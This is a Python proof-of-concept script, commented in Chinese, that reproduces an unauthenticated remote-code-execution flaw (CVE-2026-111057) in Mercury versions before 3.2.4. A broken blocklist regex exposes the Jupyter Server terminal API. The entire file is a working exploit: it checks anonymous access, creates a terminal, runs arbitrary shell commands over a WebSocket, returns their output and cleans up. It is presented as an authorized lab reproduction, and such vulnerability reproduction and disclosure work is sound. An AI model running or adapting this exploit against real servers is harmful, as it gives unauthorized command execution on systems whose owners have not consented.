#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2026-111057 复现 PoC —— Mercury < 3.2.4 未认证终端 RCE

原理: block_handler.py 的 BLOCKED_PATTERNS 中 /lab 正则末尾漏写逗号,
      Python 隐式拼接把 /lab 与 /api/terminals 两条正则拼成一条,
      导致匿名用户可访问 Jupyter Server 的终端 API。

复现流程:
  1. GET  /api/terminals        -> 200 (漏洞特征; 修复版返回 403)
  2. POST /api/terminals        -> 201 创建终端 (name 字段)
  3. WS   /terminals/websocket/{name} -> 发送 stdin, 读取 stdout
  4. DELETE /api/terminals/{name}     -> 清理现场

用法:
  python reproduce.py http://127.0.0.1:8323
  python reproduce.py http://127.0.0.1:8323 --cmd "id && cat /etc/os-release | head -1"

依赖: pip install requests websocket-client
"""
import argparse
import json
import sys
import time

import requests
import websocket  # websocket-client

requests.packages.urllib3.disable_warnings()

UA = "CVE-2026-111057-reproduce/1.0 (authorized-lab)"


def log(tag, msg):
    print(f"[*] [{tag}] {msg}")


def check_terminals_api(base, timeout=10):
    """步骤1: 匿名探测 /api/terminals 是否被 blocklist 放过"""
    r = requests.get(f"{base}/api/terminals",
                     headers={"User-Agent": UA},
                     timeout=timeout, verify=False, allow_redirects=False)
    log("recon", f"GET /api/terminals -> HTTP {r.status_code} {r.text[:120]!r}")
    return r.status_code == 200


def create_terminal(base, timeout=10):
    """步骤2: 匿名创建终端"""
    r = requests.post(f"{base}/api/terminals",
                      headers={"User-Agent": UA, "Content-Type": "application/json"},
                      json={}, timeout=timeout, verify=False)
    if r.status_code not in (200, 201):  # jupyter_server 新版返回 200, 旧版 201
        log("exploit", f"POST /api/terminals -> HTTP {r.status_code}, 创建失败")
        return None
    name = r.json().get("name")
    log("exploit", f"POST /api/terminals -> 201, terminal name={name}")
    return name


def exec_over_ws(base, name, cmd, timeout=15):
    """步骤3: WebSocket 通道执行命令并回收输出"""
    ws_url = base.replace("http://", "ws://").replace("https://", "wss://") \
             + f"/terminals/websocket/{name}"
    ws = websocket.create_connection(
        ws_url, timeout=timeout,
        header=[f"User-Agent: {UA}"],
        origin=base,
        suppress_origin=False,
    )
    output = []
    try:
        # 发送 stdin: ["stdin", "cmd\n"]
        ws.send(json.dumps(["stdin", cmd + "\n"]))
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                ws.settimeout(max(0.1, deadline - time.time()))
                msg = json.loads(ws.recv())
            except (websocket.WebSocketTimeoutException, TimeoutError):
                break
            if msg[0] == "stdout":
                output.append(msg[1])
                # 简单判定: 收到换行结尾的输出且命令大概率执行完
                if output and output[-1].endswith("\n") and len(output) > 1:
                    break
    finally:
        ws.close()
    return "".join(output)


def cleanup(base, name, timeout=10):
    """步骤4: 删除终端, 不留资源"""
    r = requests.delete(f"{base}/api/terminals/{name}",
                        headers={"User-Agent": UA},
                        timeout=timeout, verify=False)
    log("cleanup", f"DELETE /api/terminals/{name} -> HTTP {r.status_code}")


def main():
    ap = argparse.ArgumentParser(description="CVE-2026-111057 Mercury unauth terminal RCE PoC")
    ap.add_argument("target", help="目标基础 URL, 如 http://127.0.0.1:8323")
    ap.add_argument("--cmd", default="id", help="要执行的命令 (默认 id)")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    log("info", f"target = {base}")

    if not check_terminals_api(base):
        log("result", "匿名访问 /api/terminals 被拦截 -> 目标不存在漏洞或已修复 (>=3.2.4)")
        sys.exit(0)

    log("result", "匿名可访问 /api/terminals -> 存在 CVE-2026-111057")
    name = create_terminal(base)
    if not name:
        sys.exit(1)

    log("exploit", f"执行命令: {args.cmd}")
    out = exec_over_ws(base, name, args.cmd)
    # 第一条 stdout 通常是回显的命令本身, 原样打印供人工核对
    print("----- command output -----")
    print(out.strip() or "(no output)")
    print("--------------------------")

    cleanup(base, name)
    if "uid=" in out:
        log("result", "RCE 复现成功 (输出包含 uid=)")
    else:
        log("result", "终端通道已建立, 但输出未匹配 uid=, 请人工核对")


if __name__ == "__main__":
    main()
